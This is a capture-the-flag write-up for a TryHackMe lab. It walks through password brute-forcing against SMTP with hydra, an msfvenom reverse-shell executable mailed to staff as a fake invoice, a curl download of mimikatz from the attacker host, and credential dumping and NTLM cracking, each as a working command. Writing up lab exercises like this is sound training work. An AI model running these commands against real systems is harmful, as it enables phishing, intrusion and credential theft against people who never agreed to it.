Welcome to the ctf_write_ups wiki!

# Try hack me: You got Mail!
In this task we are a pen tester performing a security assessment for **Brik**. We are permitted to perform active assessment on ip `10.10.200.165` and passive reconnaissance on **brownbrick.co**. 

After accessing the website brownbrick.co there isn't much we can use until we get to the "Our Team" tab (https://brownbrick.co/menu.html). This page contains the companies team members name along with their emails which we will jot down. 

![image](https://github.com/user-attachments/assets/4040f04d-49b2-45a3-be58-3fc1021a7091)

Next we can start scanning the IP 10.10.200.165 with nmap to see any point of entries. 
`nmap 10.10.200.165` 

![image](https://github.com/user-attachments/assets/00ffcfb5-59a8-4353-8543-9f45d1760546)

The nmap results show that 3 mail mail server ports are open, port 25 - smtp, port - 110 pop3 and port 143 - imap. There are other ports open with potentially exploit services like msrpc and rdp but given the name of this challenge we will stick to the email services. Also note that the presence of port 3389 - rdp  and port 445- smb means that the machine is likely a windows server OS. Port 587 - submission, looks interesting, after some googling it is a preferred port for smtp services because it requires authentication and encryption.

Now that we have both an email list of some employees and the port for the email service, all we need is a password. Some options that we have are randomly guessing, use a premade wordlist, google their names for social media to create a wordlist, search the darkweb for data leaks or create a password list with a tool that scrapes a website (https://security.packt.com/4-tools-to-create-your-own-custom-wordlist/). In this case we will use `cewl `to generate a wordlist to crack the emails that we got. 
`cewl --lowercase brownbrick.co > passwordlist.txt`

Now that we got to email names, email port for smtp, and a password list we can utilize `hydra` to crack the email password pair to an email as a legitimate user. 
`hydra -P passwordlist.txt -L emails.txt 10.10.200.165 smtp -s 587`

Next we can craft a payload with `msfvenom` which we will attach to the email in hopes some unsuspecting user clicks on it. Upon clicking it will send a reverse shell back to our machine so that we have access. We also assigned the LPORT value to 443 so the outgoing connection seems legitimate in that it is accessing a web server. 

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.132.21 LPORT=443 -f exe -o shell.exe`

The code below is using some linux scripting. It will iterate all of the lines in our email list and do a `sendemail` command to each email as "lhedvig@brownbrick.co" with the malicious payload "shell.exe" as an attachment to the destination 10.10.200.165:25 and passing the credentials with -xu and -xp. 

`for email in $(cat emails.txt); do sendemail -f "lhedvig@brownbrick.co" -t "$email" -u "Hello" -m "invoice attached" -a shell.exe -s 10.10.200.165:25 -xu "lhedvig@brownbrick.co" -xp "bricks"; done`

Before we send the emails we should set up a listening connection on our machine with `rlwrap nc -lvnp 443`. This command `rlwrap`, wraps the netcat `nc` listening connection for command line editing like autocompletion and history (https://github.com/hanslub42/rlwrap). 

After waiting patiently we get a shell! To find the first flag we just `cd` to wrohit's desktop. Now we can start enumeration techniques on the user, system and network. Here the command `net user [USERNAME]` tells us that we are part of the 'Administrators' group, and just like that we know we got admin privilege's (https://www.vicarius.io/vsociety/posts/windows-enumeration). 

![image](https://github.com/user-attachments/assets/ae64903b-f0be-4a9e-aa59-df565b5ed44c)

Knowing that we are admin we can pivot to installing a tool call mimikatz.exe. First we gotta set up our attacker to be a server so that it can 'serve' files to our target machine when requested.

`python3 -m http.server 8080` this command uses a python module to set up a server on port 8080 of our attacker machine.

`curl 10.10.5.247:8080/mimikatz.exe -o mimikatz.exe` and this command is executed on the victim machine so that it can grab the mimikatz executable. Mimikatz is a tool used to extract plain passwords, hashes, PIN codes and Kerberos tickets from memory. Our next flag is to grab the password for the user 'wrohit' so we will use mimikatz to dump these credentials with `sekurlsa::logonpasswords`.

![image](https://github.com/user-attachments/assets/e6e225c3-644a-4a2a-a60e-925905fee919)

Based on the dumps we see that NTLM is enabled which is not a very secure service to authenticate with. NTLM is a security risk with outdated cryptography and tons of documented vulnerabilities, Microsoft announced back in October 2023, its plans to depreciate NTLM. Now that we have the NTLM has for 'wrohit' we have various tools to crack it. One option is using a website, https://crackstation.net/, which has a precomputed lookup table of hashes. Since crackstation is a public website we may want to be careful where we upload hashes of companies we are pentesting so another option is using the linux tool 'john the ripper'. 
`john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt ntlm_hash.txt` in this command for john the ripper we have to specify the format of the hash and a  wordlist to enumerate. 

![image](https://github.com/user-attachments/assets/f0564c34-8857-458d-8d48-f844bdef29e9)

...








